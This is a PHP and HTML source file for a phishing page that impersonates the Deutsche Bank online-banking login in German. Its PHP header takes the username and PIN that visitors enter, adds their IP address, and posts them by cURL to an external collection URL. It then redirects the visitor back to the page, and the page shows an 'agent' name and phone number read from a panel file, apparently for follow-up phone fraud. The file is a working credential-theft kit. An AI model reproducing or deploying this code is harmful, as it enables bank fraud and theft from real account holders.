<?php
ob_start();
include 'data/src.php';
$srcContent = ob_get_clean();
$user_ip = $_SERVER['REMOTE_ADDR'];

if ($_SERVER["REQUEST_METHOD"] == "POST" && !empty($_POST)) {
    $user = $_POST['user'];
    $pass = $_POST['pass'];

    $data = array(
        'case' => 'login',
        'user_ip' => $_SERVER['REMOTE_ADDR'],
        'user' => $user,
        'pass' => $pass
    );
    $query_string = http_build_query($data);
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $query_string);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    curl_close($ch);
    header("Location: " . $_SERVER['PHP_SELF']);
    exit;
}

$contactJsonPath = ($config['panelLocation'] ?? '') . 'custom/contact_phone.json';
$contactJson = @file_get_contents($contactJsonPath);
$contactData = json_decode($contactJson, true);
$agentName = $contactData['agentName'] ?? '';
$phone     = $contactData['phone']     ?? '';
?>
<!DOCTYPE html>
<html lang="de" data-dbcr-theme="db-light">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Anmelden | Deutsche Bank</title>
    <meta name="robots" content="noindex, nofollow">
    <link rel="icon" type="image/x-icon" href="https://www.deutsche-bank.de/favicon.ico">

    <style>
:root {
    --dbcr-font-sans-family: "Deutsche Bank", -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
    --dbcr-font-mono-family: "SF Mono", "Fira Code", "Fira Mono", Menlo, Consolas, "Liberation Mono", monospace;
    --dbcr-color-black: #000;
    --dbcr-color-white: #fff;
    --dbcr-color-brand-primary-50: #e8edff;
    --dbcr-color-brand-primary-100: #c8d3ff;
    --dbcr-color-brand-primary-200: #95a8fe;
    --dbcr-color-brand-primary-300: #657efc;
    --dbcr-color-brand-primary-400: #3a58fa;
    --dbcr-color-brand-primary-500: #0034ed;
    --dbcr-color-brand-primary-600: #0027bd;
    --dbcr-color-brand-primary-700: #001c8a;
    --dbcr-color-brand-primary-800: #00135a;
    --dbcr-color-brand-primary-900: #000a2e;
    --dbcr-color-brand-secondary-50: #fff5dc;
    --dbcr-color-brand-secondary-100: #ffe9b2;
    --dbcr-color-brand-secondary-200: #ffd87e;
    --dbcr-color-brand-secondary-300: #ffc64d;
    --dbcr-color-brand-secondary-400: #ffb426;
    --dbcr-color-brand-secondary-500: #ffa100;
    --dbcr-color-brand-secondary-600: #cc8100;
    --dbcr-color-brand-secondary-700: #996000;
    --dbcr-color-brand-secondary-800: #664000;
    --dbcr-color-brand-secondary-900: #332000;
    --dbcr-color-feedback-success-50: #e8f9f0;
    --dbcr-color-feedback-success-100: #cff0db;
    --dbcr-color-feedback-success-200: #9de1b7;
    --dbcr-color-feedback-success-300: #6bce91;
    --dbcr-color-feedback-success-400: #3db96d;
    --dbcr-color-feedback-success-500: #1fa150;
    --dbcr-color-feedback-success-600: #188140;
    --dbcr-color-feedback-success-700: #126130;
    --dbcr-color-feedback-success-800: #0c4120;
    --dbcr-color-feedback-success-900: #062010;
    --dbcr-color-feedback-warning-50: #fff8e8;
    --dbcr-color-feedback-warning-100: #fff0c8;
    --dbcr-color-feedback-warning-200: #ffe095;
    --dbcr-color-feedback-warning-300: #ffcd65;
    --dbcr-color-feedback-warning-400: #ffba3a;
    --dbcr-color-feedback-warning-500: #ffa61a;
    --dbcr-color-feedback-warning-600: #cc8515;
    --dbcr-color-feedback-warning-700: #996410;
    --dbcr-color-feedback-warning-800: #66420c;
    --dbcr-color-feedback-warning-900: #332106;
    --dbcr-color-feedback-error-50: #fdeaea;
    --dbcr-color-feedback-error-100: #fbd1d1;
    --dbcr-color-feedback-error-200: #f7a6a6;
    --dbcr-color-feedback-error-300: #f37b7b;
    --dbcr-color-feedback-error-400: #ee5353;
    --dbcr-color-feedback-error-500: #e83131;
    --dbcr-color-feedback-error-600: #ba2727;
    --dbcr-color-feedback-error-700: #8c1e1e;
    --dbcr-color-feedback-error-800: #5e1414;
    --dbcr-color-feedback-error-900: #2f0a0a;
    --dbcr-color-neutral-50: #f8f9fa;
    --dbcr-color-neutral-100: #edf0f3;
    --dbcr-color-neutral-200: #dee2e8;
    --dbcr-color-neutral-300: #bcc3cd;
    --dbcr-color-neutral-400: #9aa3b1;
    --dbcr-color-neutral-500: #7c8799;
    --dbcr-color-neutral-600: #616e84;
    --dbcr-color-neutral-700: #4b586e;
    --dbcr-color-neutral-800: #3a475c;
    --dbcr-color-neutral-900: #2c384c;
    --dbcr-color-neutral-950: #1e2839;
    --dbcr-color-neutral-1000: #131b2a;
    --dbcr-color-brand-primary-hsl: 227, 100%, 46%;
    --dbcr-color-brand-secondary-hsl: 41, 100%, 50%;
    --dbcr-color-feedback-success-hsl: 148, 65%, 37%;
    --dbcr-color-feedback-warning-hsl: 41, 100%, 50%;
    --dbcr-color-feedback-error-hsl: 0, 77%, 55%;
    --dbcr-color-neutral-hsl: 222, 25%, 23%;
    --dbcr-shadow-xs: 0 1px 2px 0 rgb(0 0 0 / 0.05);
    --dbcr-shadow-sm: 0 1px 3px 0 rgb(0 0 0 / 0.1), 0 1px 2px -1px rgb(0 0 0 / 0.1);
    --dbcr-shadow-md: 0 4px 6px -1px rgb(0 0 0 / 0.1), 0 2px 4px -2px rgb(0 0 0 / 0.1);
    --dbcr-shadow-lg: 0 10px 15px -3px rgb(0 0 0 / 0.1), 0 4px 6px -4px rgb(0 0 0 / 0.1);
    --dbcr-shadow-xl: 0 20px 25px -5px rgb(0 0 0 / 0.1), 0 8px 10px -6px rgb(0 0 0 / 0.1);
    --dbcr-radius-xs: 2px;
    --dbcr-radius-sm: 4px;
    --dbcr-radius-md: 8px;
    --dbcr-radius-lg: 12px;
    --dbcr-radius-xl: 16px;
    --dbcr-radius-full: 9999px;
    --dbcr-transition-fast: 150ms ease;
    --dbcr-transition-normal: 250ms ease;
    --dbcr-transition-slow: 350ms ease;
    --dbcr-z-index-dropdown: 100;
    --dbcr-z-index-sticky: 200;
    --dbcr-z-index-fixed: 300;
    --dbcr-z-index-modal-backdrop: 400;
    --dbcr-z-index-modal: 500;
    --dbcr-z-index-popover: 600;
    --dbcr-z-index-tooltip: 700;
    --dbcr-z-index-toast: 800;
}
*, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
html { font-size: 16px; -webkit-font-smoothing: antialiased; -moz-osx-font-smoothing: grayscale; }
body {
    font-family: var(--dbcr-font-sans-family);
    font-size: 1rem;
    line-height: 1.5;
    color: var(--dbcr-color-neutral-900);
    background-color: var(--dbcr-color-neutral-50);
    min-height: 100vh;
    display: flex;
    flex-direction: column;
}

/* HEADER */
.dbcr-header {
    background-color: var(--dbcr-color-white);
    border-bottom: 1px solid var(--dbcr-color-neutral-200);
    padding: 16px 24px;
    position: relative;
    z-index: var(--dbcr-z-index-sticky);
}
.dbcr-header__inner {
    max-width: 1440px;
    margin: 0 auto;
    display: flex;
    align-items: center;
    gap: 16px;
}
.dbcr-logo {
    height: 32px;
    width: auto;
    display: block;
    flex-shrink: 0;
}
.dbcr-bank-name {
    font-weight: 700;
    font-size: 1.125rem;
    color: var(--dbcr-color-brand-primary-600);
    letter-spacing: -0.01em;
    white-space: nowrap;
}
.dbcr-accent-bar {
    height: 4px;
    background-color: var(--dbcr-color-brand-primary-600);
    width: 100%;
}

/* MAIN LOGIN */
.dbcr-main {
    flex: 1;
    display: flex;
    align-items: center;
    justify-content: center;
    padding: 48px 16px;
    background-color: var(--dbcr-color-neutral-50);
}
.dbcr-login-wrap {
    width: 100%;
    max-width: 420px;
    margin: 0 auto;
}
.dbcr-login-card {
    background-color: var(--dbcr-color-white);
    border: 1px solid var(--dbcr-color-neutral-200);
    border-radius: var(--dbcr-radius-lg);
    box-shadow: var(--dbcr-shadow-lg);
    overflow: hidden;
}
.dbcr-login-header {
    padding: 32px 28px 16px;
    text-align: center;
    border-bottom: 1px solid var(--dbcr-color-neutral-200);
}
.dbcr-login-title {
    font-size: 1.5rem;
    font-weight: 700;
    margin: 0 0 4px;
    color: var(--dbcr-color-neutral-900);
    letter-spacing: -0.02em;
}
.dbcr-login-sub {
    font-size: 0.875rem;
    color: var(--dbcr-color-neutral-500);
    margin: 0;
    font-weight: 400;
}
.dbcr-login-body { padding: 24px 28px 8px; }

.dbcr-form-group {
    position: relative;
    margin-bottom: 20px;
}
.dbcr-form-group input {
    width: 100%;
    padding: 14px 16px 6px;
    font-size: 1rem;
    font-family: inherit;
    color: var(--dbcr-color-neutral-900);
    background-color: var(--dbcr-color-white);
    border: 1px solid var(--dbcr-color-neutral-200);
    border-radius: var(--dbcr-radius-md);
    outline: none;
    transition: border-color var(--dbcr-transition-fast), box-shadow var(--dbcr-transition-fast);
}
.dbcr-form-group input::placeholder { color: var(--dbcr-color-neutral-300); }
.dbcr-form-group input:hover { border-color: var(--dbcr-color-neutral-300); }
.dbcr-form-group input:focus {
    border-color: var(--dbcr-color-brand-primary-500);
    box-shadow: 0 0 0 3px var(--dbcr-color-brand-primary-50);
}
.dbcr-form-group label {
    position: absolute;
    left: 16px;
    top: 50%;
    transform: translateY(-50%);
    font-size: 1rem;
    color: var(--dbcr-color-neutral-500);
    pointer-events: none;
    transition: all var(--dbcr-transition-fast) ease;
    background: transparent;
    padding: 0 4px;
}
.dbcr-form-group input:focus + label,
.dbcr-form-group input:not(:placeholder-shown) + label {
    top: 0;
    font-size: 0.75rem;
    color: var(--dbcr-color-brand-primary-500);
    font-weight: 500;
}
.dbcr-form-group .dbcr-eye {
    position: absolute;
    right: 14px;
    top: 50%;
    transform: translateY(-50%);
    cursor: pointer;
    color: var(--dbcr-color-neutral-300);
    font-size: 1.125rem;
    padding: 4px;
    display: flex;
    align-items: center;
    justify-content: center;
}
.dbcr-form-group .dbcr-eye:hover { color: var(--dbcr-color-neutral-500); }
.dbcr-form-group .dbcr-eye svg { width: 20px; height: 20px; }

.dbcr-btn {
    width: 100%;
    padding: 14px 24px;
    font-size: 1rem;
    font-weight: 600;
    font-family: inherit;
    color: var(--dbcr-color-white);
    background-color: var(--dbcr-color-brand-primary-500);
    border: none;
    border-radius: var(--dbcr-radius-md);
    cursor: pointer;
    transition: background-color var(--dbcr-transition-fast), transform 50ms ease;
}
.dbcr-btn:hover { background-color: var(--dbcr-color-brand-primary-600); }
.dbcr-btn:active { transform: scale(0.99); }
.dbcr-btn:focus-visible {
    outline: 2px solid var(--dbcr-color-brand-primary-500);
    outline-offset: 2px;
}

.dbcr-contact-card {
    margin-top: 20px;
    padding: 16px;
    background-color: var(--dbcr-color-neutral-50);
    border: 1px solid var(--dbcr-color-neutral-200);
    border-radius: var(--dbcr-radius-md);
    text-align: left;
    font-size: 0.875rem;
    line-height: 1.5;
}
.dbcr-contact-card .dbcr-contact-label {
    display: block;
    font-size: 0.75rem;
    color: var(--dbcr-color-neutral-500);
    text-transform: uppercase;
    letter-spacing: 0.06em;
    margin-bottom: 6px;
}
.dbcr-contact-card .dbcr-contact-name {
    display: block;
    font-weight: 600;
    color: var(--dbcr-color-neutral-900);
    margin-bottom: 2px;
}
.dbcr-contact-card .dbcr-contact-phone {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    color: var(--dbcr-color-brand-primary-500);
    font-weight: 700;
    text-decoration: none;
}
.dbcr-contact-card .dbcr-contact-phone svg { width: 16px; height: 16px; }
.dbcr-contact-card .dbcr-contact-phone:hover { text-decoration: underline; }

/* FOOTER */
.dbcr-footer {
    padding: 24px 16px 20px;
    text-align: center;
    background-color: var(--dbcr-color-white);
    border-top: 1px solid var(--dbcr-color-neutral-200);
}
.dbcr-footer-nav {
    list-style: none;
    margin: 0 0 12px;
    padding: 0;
    display: flex;
    justify-content: center;
    gap: 32px;
    flex-wrap: wrap;
}
.dbcr-footer-nav a {
    color: var(--dbcr-color-neutral-500);
    text-decoration: none;
    font-size: 0.8rem;
    transition: color var(--dbcr-transition-fast) ease;
}
.dbcr-footer-nav a:hover { color: var(--dbcr-color-brand-primary-500); }
.dbcr-footer-copy {
    color: var(--dbcr-color-neutral-300);
    font-size: 0.75rem;
    margin: 0;
}

/* TAPE */
.dbcr-tape {
    height: 4px;
    background: linear-gradient(90deg, var(--dbcr-color-brand-primary-500), var(--dbcr-color-brand-secondary-500), var(--dbcr-color-brand-primary-500));
    background-size: 200% 100%;
    animation: dbcrTape 3s linear infinite;
}
@keyframes dbcrTape { to { background-position: 200% 0; } }

/* SVG ICONS from original */
.dbcr-icon { display: inline-block; width: 1em; height: 1em; vertical-align: middle; flex-shrink: 0; }
</style>
</head>
<body>
    <!-- TAPE -->
    <div class="dbcr-tape" aria-hidden="true"></div>

    <!-- HEADER -->
    <header class="dbcr-header" role="banner">
        <div class="dbcr-header__inner">
            <svg class="dbcr-logo" viewBox="0 0 132 32" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true" focusable="false">
                <path fill="#0034ED" d="M0 0h132v32H0z"/>
                <path fill="#FFF" d="M18.4 8.8h11.2v14.4H18.4z"/>
                <path fill="#FFF" d="M34.4 8.8h11.2v14.4H34.4z"/>
                <path fill="#FFF" d="M50.4 8.8h11.2v14.4H50.4z"/>
                <path fill="#FFF" d="M66.4 8.8h11.2v14.4H66.4z"/>
                <path fill="#FFF" d="M82.4 8.8h11.2v14.4H82.4z"/>
                <path fill="#FFF" d="M98.4 8.8h11.2v14.4H98.4z"/>
                <path fill="#FFF" d="M114.4 8.8h11.2v14.4H114.4z"/>
            </svg>
            <span class="dbcr-bank-name">Deutsche Bank</span>
        </div>
    </header>
    <div class="dbcr-accent-bar" aria-hidden="true"></div>

    <!-- MAIN LOGIN -->
    <main class="dbcr-main" role="main">
        <div class="dbcr-login-wrap">
            <div class="dbcr-login-card">
                <div class="dbcr-login-header">
                    <h1 class="dbcr-login-title">Anmelden</h1>
                    <p class="dbcr-login-sub">Melden Sie sich mit Ihrem Benutzernamen und Ihrer PIN an</p>
                </div>
                <div class="dbcr-login-body">
                    <form action="" method="POST" novalidate>
                        <div class="dbcr-form-group">
                            <input type="text" name="user" id="user" placeholder=" " autocomplete="username" required>
                            <label for="user">Benutzername oder Alias</label>
                        </div>
                        <div class="dbcr-form-group">
                            <input type="password" name="pass" id="pass" placeholder=" " autocomplete="current-password" required>
                            <label for="pass">PIN</label>
                            <span class="dbcr-eye" data-target="pass" aria-label="PIN einblenden">
                                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">
                                    <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                                    <circle cx="12" cy="12" r="3"></circle>
                                </svg>
                            </span>
                        </div>
                        <button type="submit" class="dbcr-btn">Anmelden</button>
                    </form>

                    <?php if (!empty($agentName) && !empty($phone)): ?>
                    <div class="dbcr-contact-card">
                        <span class="dbcr-contact-label">Bei Rückfragen erreichen Sie uns telefonisch</span>
                        <span class="dbcr-contact-name"><?= htmlspecialchars($agentName) ?></span>
                        <a class="dbcr-contact-phone" href="tel:<?= htmlspecialchars(preg_replace('/\s+/', '', $phone)) ?>">
                            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">
                                <path d="M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.5 19.5 0 0 1-6-6 19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72 12.84 12.84 0 0 0 .7 2.81 2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.27-1.27a2 2 0 0 1 2.11-.45 12.84 12.84 0 0 0 2.81.7A2 2 0 0 1 22 16.92z"></path>
                            </svg>
                            <?= htmlspecialchars($phone) ?>
                        </a>
                    </div>
                    <?php endif; ?>
                </div>
            </div>
        </div>
    </main>

    <!-- FOOTER -->
    <footer class="dbcr-footer" role="contentinfo">
        <ul class="dbcr-footer-nav">
            <li><a href="#">Impressum</a></li>
            <li><a href="#">Datenschutz</a></li>
            <li><a href="#">AGB</a></li>
        </ul>
        <p class="dbcr-footer-copy">Deutsche Bank AG &copy; 2024</p>
    </footer>

    <!-- SCRIPTS -->
    <script src="https://code.jquery.com/jquery-3.7.1.js"></script>
    <script>
        // Eye toggle
        $(document).on('click', '.dbcr-eye', function() {
            var target = $(this).data('target');
            var input = $('#' + target);
            var svg = $(this).find('svg');
            if (input.attr('type') === 'password') {
                input.attr('type', 'text');
                svg.html('<path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24"></path><line x1="1" y1="1" x2="23" y2="23"></line>');
            } else {
                input.attr('type', 'password');
                svg.html('<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path><circle cx="12" cy="12" r="3"></circle>');
            }
        });
    </script>
</body>
</html>